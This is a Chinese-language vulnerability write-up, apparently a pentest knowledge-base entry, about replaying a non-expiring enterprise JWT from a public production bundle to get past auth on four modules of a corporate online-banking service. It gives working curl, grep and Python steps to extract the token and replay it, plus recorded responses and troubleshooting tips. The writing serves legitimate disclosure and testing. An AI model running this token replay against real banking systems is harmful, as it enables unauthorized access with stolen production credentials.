# OBE 四模块 BFF 鉴权层接受 bundle 内永久企业 JWT（401 穿透判定表）

## 结论（一句话）
与 haberes/nominas（见同族条目 `obe-haberes-nominas-bundle-hardcoded-nonexpiring-jwt`）同一枚、
从公开生产 bundle 匿名取到的 HS256 企业 JWT（payload 含企业租户 claims，`exp` ≈ 2100，等同永不过期），
在 **debin-bff / cuentas-home / familia-fondos / cambios** 四个模块 BFF 上同样被鉴权层接受：
**匿名 401 → 加 `Authorization: Bearer` 后 401 消失**，请求落到应用/业务层
（.NET 500 异常栈、Spring 应用层 404 JSON、400 参数校验空体）。

鉴权层只验 HS256 签名，不验 `exp`，也不校验调用者与该企业身份的归属。
该身份在这四个模块下没有对应产品/配置，**未返回业务数据**，故按「鉴权层绕过」记 **medium**。
`cash-pooling` 是反例：同一 token 仍 401。

## 前置条件
- 目标为 OBE 企业网银 SPA：SPA 在 `/obe/`，模块 API 在 `/obe/modulos/<modulo>/api/v1.0/`。
- 公网 443 可达，**无需账号 / Cookie / 会话**。
- 直连：`curl --noproxy '*'` 或 `python requests.Session().trust_env=False`
  （挂代理会拿到代理页，造出假 200/假 401，这是本类目标最常见的误判）。
- 限速 ≥3s/请求，全程只 GET；不要发 POST/DELETE 写面。
- 令牌来自公开 bundle，但它是**真实生产凭据**：报告、工单、知识库必须脱敏。

## 第 0 步：取令牌（机制同 haberes 条目，此处只列要点）
```bash
BASE=https://<OBE_HOST>
curl -sS --noproxy '*' "$BASE/obe/modulos/haberes/" -o haberes.html
grep -oE 'src="[^"]+\.js"' haberes.html      # → /obe/modulos/haberes/800.<hash>.js
curl -sS --noproxy '*' -o b_haberes.js "$BASE/obe/modulos/haberes/800.<hash>.js"
grep -oE 'sessionInfoForCDA=[^;]+' b_haberes.js | head
grep -oE 'eyJhbGciOiJIUzI1NiJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' b_haberes.js | sort -u
```
解 payload（判据：`exp` 远大于当前时间 ≈2100，且 claims 含企业租户字段 =
企业级长期凭据，不是演示号）：
```python
import base64, json, re
js = open('b_haberes.js','rb').read().decode('utf-8','ignore')
tok = re.search(r'eyJhbGciOiJIUzI1NiJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+', js).group(0)
p = tok.split('.')[1]; p += '=' * (-len(p) % 4)
print(json.loads(base64.urlsafe_b64decode(p)))
# {"cuil":"<REDACTED>","usuario":"<REDACTED>","uuidSesion":"<REDACTED>",
#  "cuitEmpresaSeleccionada":"<REDACTED>","nombreEmpresaSeleccionada":"<REDACTED>",
#  "numeroDocumentoUsuario":"<REDACTED>","exp":4132841809}
```
chunk 哈希每次构建会变，必须现取；不要硬编哈希。

## 第 1 步：A/B 对照（核心判据）
每个模块发两次**完全相同**的 GET：一次不带 Authorization（基线 401），一次带同一 token。
只增一个头，其他请求头保持不变（`Origin/Referer: https://<OBE_HOST>/obe/`）：
```bash
JWT='<BUNDLE_JWT>'
for u in \
  "/obe/modulos/debin-bff/api/v1.0/features" \
  "/obe/modulos/debin-bff/api/v1.0/cuentas/permisos" \
  "/obe/modulos/cuentas-home/api/v1.0/zz-rand-26177" \
  "/obe/modulos/familia-fondos/api/v1.0/inversiones/movimientos" \
  "/obe/modulos/cambios/api/v1.0/cambios/estado" ; do
  echo "== $u (anon)"; curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    -H "Origin: https://<OBE_HOST>" -H "Referer: https://<OBE_HOST>/obe/" "https://<OBE_HOST>$u"
  echo "== $u (token)"; curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    -H "Authorization: Bearer $JWT" -H "Origin: https://<OBE_HOST>" -H "Referer: https://<OBE_HOST>/obe/" \
    "https://<OBE_HOST>$u"
  sleep 3
done
```

## 第 2 步：实测回显（2026-11-10，原样记录，token 已脱敏）
| 模块 / 端点 | 匿名 | 带 bundle 企业 JWT | 判读 |
|---|---|---|---|
| debin-bff `GET /api/v1.0/features` | 401 / 289B<br>`{"estado":"Unauthorized","codigo":"401",... "System.Security.Authentication.AuthenticationException: Unauthorized"}` | **500 / 318B**<br>`{"codigo":"00001","titulo":"Error técnico genérico","detalle":"System.InvalidOperationException: Sequence contains no matching element"}` | 401 消失，进入 .NET 业务层 |
| debin-bff `GET /api/v1.0/cuentas/permisos` | 401 / 297B（同型） | **500 / 326B**（同型 InvalidOperationException） | 同上 |
| cuentas-home `GET /api/v1.0/zz-rand-26177` | 401 / 0B | **404 / 118B**<br>`{"timestamp":...,"status":404,"error":"Not Found","path":"/obe/modulos/cuentas-home/api/v1.0/zz-rand-26177"}` | 全局鉴权过滤器被穿透，返回应用层 404 |
| familia-fondos `GET /api/v1.0/inversiones/movimientos` | 401 / 138B<br>`{"codigo":401,"detalle":"Full authentication is required to access this resource"}` | **400 / 0B** | Spring Security 链接受令牌，进入参数/业务校验 |
| cambios `GET /api/v1.0/cambios/estado` | 401 / 138B（同上） | **400 / 0B** | 同上 |
| **cash-pooling（反例）** `GET /api/v1.0/datos-login` | 401 / 0B | **401 / 0B** | 该模块拒绝同一令牌，别计入接受面 |

另一条 `cuentas-adhesiones-debin` 亦为匿名 401、带同 token 仍 401。

## 判据
- **成立**：同一 URL 仅增加 `Authorization: Bearer <bundle JWT>` 后，401 消失且出现
  `.NET` 异常栈 / 应用层 404 JSON / 400 参数校验空体 —— 证明请求已越过鉴权层进入业务层。
- **不成立**：带 token 与匿名响应逐字节相同（含仍 401）；或去掉 Authorization 也返回 500/400/404
  （说明是端点本身无鉴权或路径错误，不是「令牌被接受」）。
- **不能夸大的边界**：进入业务层 ≠ 拿到业务数据。本批四个模块该企业身份无产品/配置，
  仅回 500/400/404，未读到账户、余额、交易等数据；因此危害评级 medium。

## 失败 / 误判排查
1. 所有请求都 200 但 body 是 HTML → 走了代理，改 `--noproxy '*'` / `trust_env=False`。
2. 带 token 仍 401，且 `WWW-Authenticate` 提到 issuer/invalid signature → 令牌不属于本 host 或已轮换，
   回 `/obe/` bundle 重新取。
3. 改了 payload 的 `usuario`/`exp` 后 401 → 正常：HS256 签名仍有效，改了就废；
   bundle 内没有 HS256 密钥，**只能重放既有令牌，不能伪造任意企业身份**。
4. 换出口 IP 或 24h 后复测，带 token 恢复 401/403 → 可能已补 exp/issuer 校验，按证伪处理。
5. 200 但业务字段为空 / 500 异常 → 是该身份无业务 persona 或配置缺失，
   不要在参数、时间窗、分页上反复消耗请求预算；换模块或换身份。

## 证伪条件
- 上述端点去掉 Authorization 也返回 500/400/404；或
- 带 token 与匿名响应逐字节相同；或
- 篡改 payload 保留原签名仍返回 200（说明签名校验也失效，结论需重写）。

## 关联条目
- `obe-haberes-nominas-bundle-hardcoded-nonexpiring-jwt`：同一枚生产令牌的来源与在 haberes/nominas 的在线验证。
- `obe-module-bff-jwt-exp-not-validated-demo-token`：模块 BFF 不校验 exp 的机制与演示令牌重放危害面。
- `obe-haberes-payout-dataplane-empty-context-negative`：同类「认证通过但业务上下文为空」的阴性记录。